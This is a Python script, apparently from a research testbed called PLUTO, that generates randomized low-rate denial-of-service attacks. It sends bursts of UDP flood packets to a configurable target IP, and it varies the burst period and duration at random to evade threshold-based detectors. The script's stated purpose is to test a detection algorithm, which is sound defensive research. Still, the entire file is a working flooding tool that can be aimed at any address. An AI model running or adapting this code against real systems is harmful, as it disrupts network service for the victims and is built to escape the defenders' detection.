#!/usr/bin/env python3
"""
PLUTO Randomized LDoS Attacker Script
=====================================
Generates stealthy, randomized Low-Rate DoS (LDoS) attack bursts where attack period (T)
and burst duration (L) dynamically vary per burst to evade traditional threshold detectors.
Designed to test PLUTO's Adaptive Autocorrelation & Harmonic Analysis (AUHT) Algorithm 1.

Usage:
    python random_traffic.py --target 10.0.0.1 --duration 60 --flows 72
"""

import argparse
import os
import random
import socket
import sys
import time

VICTIM_IP = "10.0.0.1"
PKT_SZ    = 1400


def run_random_attack(target, flows, duration, t_min=0.5, t_max=2.5,
                       l_min=0.05, l_max=0.50, log_path="/tmp/attacker_random.log"):
    """Core randomized LDoS burst generator — importable by traffic_generator.py."""
    out_file = None
    if log_path:
        log_dir = os.path.dirname(log_path)
        if log_dir and not os.path.exists(log_dir):
            os.makedirs(log_dir, exist_ok=True)
        try:
            if os.path.exists(log_path):
                os.remove(log_path)
        except OSError:
            pass
        out_file = open(log_path, "w", buffering=1)

    def log_print(msg):
        print(msg)
        sys.stdout.flush()
        if out_file:
            out_file.write(msg + "\n")
            out_file.flush()

    ports = list(range(9000, 9000 + flows))
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

    log_print(f"[ATTACKER-RANDOM] Randomized LDoS Attack -> {target}")
    log_print(f"[ATTACKER-RANDOM] Parameters : T in [{t_min}, {t_max}]s | L in [{l_min}, {l_max}]s | Flows={flows}")
    log_print(f"[ATTACKER-RANDOM] Log File   : {log_path}\n")

    burst_n = 0
    start_time = time.time()

    try:
        while True:
            if duration > 0 and (time.time() - start_time) >= duration:
                log_print(f"[ATTACKER-RANDOM] Reached duration limit ({duration}s). Stopping attack.")
                break

            t_val = round(random.uniform(t_min, t_max), 2)
            l_val = round(random.uniform(l_min, l_max), 2)

            t0 = time.time()
            cnt = 0
            payload = b"\x00" * PKT_SZ
            burst_ports = [random.choice(ports) for _ in range(500)]
            idx = 0
            while (time.time() - t0) < l_val:
                for _ in range(50):
                    try:
                        sock.sendto(payload, (target, burst_ports[idx % 500]))
                        cnt += 1
                        idx += 1
                    except Exception:
                        pass

            burst_n += 1
            dur = time.time() - t0
            log_print(f"[ATTACKER-RANDOM] Burst #{burst_n:2d}: Sent {cnt:5d} UDP flood pkts in {dur:.3f}s (T={t_val}s, L={l_val}s)")

            gap = t_val - dur
            if gap > 0:
                time.sleep(gap)
    except KeyboardInterrupt:
        log_print("\n[ATTACKER-RANDOM] Interrupted by user.")
    finally:
        sock.close()
        log_print("[ATTACKER-RANDOM] Attack terminated.")
        if out_file:
            out_file.close()


def main():
    parser = argparse.ArgumentParser(description="PLUTO Randomized LDoS Attacker Script")
    parser.add_argument("--target",   default=VICTIM_IP, help="Victim target IP (default: 10.0.0.1)")
    parser.add_argument("--t-min",    type=float, default=0.5, help="Minimum attack period T in seconds (default: 0.5s)")
    parser.add_argument("--t-max",    type=float, default=2.5, help="Maximum attack period T in seconds (default: 2.5s)")
    parser.add_argument("--l-min",    type=float, default=0.05, help="Minimum burst duration L in seconds (default: 0.05s)")
    parser.add_argument("--l-max",    type=float, default=0.50, help="Maximum burst duration L in seconds (default: 0.50s)")
    parser.add_argument("--flows",    type=int, default=72, help="Number of attacker UDP ports/flows (default: 72)")
    parser.add_argument("--duration", type=int, default=60, help="Total attack duration in seconds (default: 60s)")
    parser.add_argument("--log",      default="/tmp/attacker_random.log", help="Log file path (default: /tmp/attacker_random.log)")
    args = parser.parse_args()

    run_random_attack(
        target=args.target, flows=args.flows, duration=args.duration,
        t_min=args.t_min, t_max=args.t_max,
        l_min=args.l_min, l_max=args.l_max,
        log_path=args.log,
    )


if __name__ == "__main__":
    main()
